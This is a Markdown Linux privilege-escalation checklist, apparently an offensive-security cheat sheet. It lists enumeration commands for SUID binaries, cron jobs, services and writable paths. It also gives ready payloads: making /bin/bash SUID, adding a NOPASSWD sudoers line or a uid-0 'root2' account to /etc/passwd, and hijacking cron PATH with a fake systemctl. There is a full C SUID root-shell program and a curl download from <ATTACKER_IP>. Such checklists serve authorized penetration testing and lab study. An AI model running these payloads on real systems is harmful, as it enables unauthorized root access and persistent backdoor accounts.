# Linux PrivEsc Checklist


## System Information

```bash
id
whoami
hostname
uname -a
cat /etc/os-release
sudo -l
```

## Users and Groups

```bash
cat /etc/passwd
cat /etc/group
getent passwd
last
```

## Sudo

```bash
sudo -l
sudo -V
```

Review each allowed command for file writes, command execution, environment control, or service restarts.

## SUID, SGID, and Capabilities

SUID binaries:

```bash
find / -perm -4000 -type f 2>/dev/null
find / -perm -u=s -type f 2>/dev/null
```

SGID binaries:

```bash
find / -perm -g=s -type f 2>/dev/null
```

Filtered SUID grep (excludes common default binaries):

```bash
find / -path /snap -prune -o -type f -user root -perm -u=s -print 2>/dev/null | grep -vE '/bin/mount$|/bin/umount$|/bin/ping$|/usr/bin/chfn$|/usr/bin/chsh$|/usr/bin/gpasswd$|/usr/bin/newgrp$|/usr/bin/passwd$|/usr/bin/su$|/usr/bin/sudo$|/usr/bin/pkexec$|/usr/bin/arping$|/bin/fusermount$|/bin/su$|/usr/lib/openssh/ssh-keysing$|/usr/lib/snapd/snap-confine$|/usr/sbin/pppd$|/usr/bin/traceroute6.iputils$|/usr/lib/dbus-1.0/dbus-daemon-launch-helper$|/usr/lib/policykit-1/polkit-agent-helper-1$|/usr/lib/eject/dmcrypt-get-device$|/usr/lib/xorg/Xorg.wrap$|/usr/bin/vmware-user-suid-wrapper$|/usr/lib/openssh/ssh-keysign$' | awk '{print "\033[32m" $0 "\033[0m"}'
```

Capabilities:

```bash
getcap -r / 2>/dev/null
```

Reference: <https://gtfobins.github.io/>

## Cron and Timers

```bash
# List user cron jobs
crontab -l

# List system-wide cron jobs
cat /etc/crontab

# View all system cron files
cat /etc/cron.d/*
cat /etc/cron.daily/*

# Check for anacron jobs
cat /etc/anacrontab

# Check for cron db files
crontab.db

ls -la /etc/cron.*
systemctl list-timers --all
```

Check who can write the script or directory used by a scheduled job.

### Writable Scripts

```bash
find /usr/bin/* -type f -perm -o+w -exec ls -l {} \;

# Replace with malicious content
echo '#!/bin/bash' > /path/to/script.sh
echo 'chmod +s /bin/bash' >> /path/to/script.sh
# OR
echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' >> /path/to/script.sh
# OR
echo 'echo "user ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers' >> /path/to/script.sh
```

### Writable Directory

```bash
find /usr/bin -type d -perm -o+w -exec ls -ld {} \;

# Replace script with malicious version
mv /path/to/script.sh /path/to/script.sh.backup
cat > /path/to/script.sh << 'EOF'
#!/bin/bash
chmod +s /bin/bash
EOF
chmod +x /path/to/script.sh
```

### PATH Edit

```bash
# Check cron PATH variable
grep PATH /etc/crontab

# Create malicious binary in writable PATH directory
echo '#!/bin/bash' > /tmp/systemctl
echo 'chmod +s /bin/bash' >> /tmp/systemctl
chmod +x /tmp/systemctl
```

### Payloads

```bash
# SUID bash
echo 'chmod +s /bin/bash' > /tmp/privesc.sh

# Copy bash with SUID
echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' > /tmp/privesc.sh

# Add to sudoers
echo 'echo "user ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers' > /tmp/privesc.sh

# Create root user
echo 'echo "root2:x:0:0:root:/root:/bin/bash" >> /etc/passwd' > /tmp/privesc.sh

/bin/bash -p
# OR
/tmp/rootbash -p
```

## Services

```bash
systemctl list-units --type=service --state=running
systemctl cat <SERVICE>
ps aux | grep -i 'root' --color=auto
```

Look for writable unit files, environment files, and service binaries.

### Process Monitoring (pspy)

Monitor I/O and cron/script execution without root: <https://github.com/DominicBreuker/pspy/blob/master/README.md>

```bash
cd /var/tmp/
# Transfer pspy32 or pspy64
chmod 755 pspy32 pspy64
./pspy<32/64>
```

### System & Config Enumeration

```bash
# Check /etc/ for non-root files, configs, or secrets
cd /etc/
ls -lsaht
ls -lsaht | grep -i '.conf' --color=auto
ls -lsaht | grep -i '.secret' --color=auto

# SSH keys
ls -lsaR /home/

# Other interesting directories
ls -lsaht /var/lib/
ls -lsaht /var/db/
ls -lsaht /opt/
ls -lsaht /tmp/
ls -lsaht /var/tmp/
ls -lsaht /dev/shm/
```

## Network

```bash
ip addr
ip route
ss -lntup
netstat -antup
netstat -tunlp
```

## Files and Permissions

Common writable directories:
- `/tmp`
- `/var/tmp`
- `/dev/shm`
- `/dev/mqueue`

```bash
find / -maxdepth 3 -type d -perm -777 2>/dev/null
find / -writable -type d 2>/dev/null
find / -type f -writable 2>/dev/null
getfacl <PATH>
```

## Sudo Baron-Samedit (CVE-2021-3156)

Vulnerable `sudo` versions:
- `1.8.2` to `1.8.31.p2`
- `1.9.0` to `1.9.5p1`

Reference: <https://github.com/worawit/CVE-2021-3156/tree/main>

## C Root Shell (SUID)

```c
#include <stdio.h>
#include <unistd.h>
#include <sys/types.h>

/*
    This program is designed to be compiled and then have its ownership
    and permissions modified to allow for privilege escalation. When a
    non-root user executes this binary with the SUID bit set, it will
    spawn a shell with root privileges.
*/

int main(void) {
    // Set the Real User ID (RUID) and Effective User ID (EUID) to 0 (root).
    // This call will only succeed if the program is run by root or if
    // the executable has the SUID bit set and is owned by root.
    if (setuid(0) != 0) {
        perror("setuid failed");
        return 1;
    }

    // Also set the Group ID (GID) to 0 for completeness.
    if (setgid(0) != 0) {
        perror("setgid failed");
        return 1;
    }

    // Prepare the arguments for the new shell process.
    // The program to run is "/bin/bash".
    // The "-p" flag is critical: it tells bash not to drop its effective
    // privileges, ensuring we get a root shell (euid=0).
    // The list of arguments must be terminated by a NULL pointer.
    char *args[] = {"/bin/bash", "-p", NULL};

    // Replace the current process with /bin/bash.
    // execve is a system call that executes a new program.
    // It takes the path to the program, the arguments, and environment variables.
    // We pass NULL for the environment to keep it simple.
    execve("/bin/bash", args, NULL);

    // The following lines will only be executed if execve() fails.
    // This is important for error checking.
    perror("execve failed");
    return 1;
}
```

## Shells and Transfers

Use only within scope and with authorization. Prefer the simplest transfer that works.

```bash
# Upgrade to PTY shell
python -c 'import pty; pty.spawn("/bin/bash")'

# File transfers
python3 -m http.server 8000
curl http://<ATTACKER_IP>:8000/<FILE> -o <FILE>
```
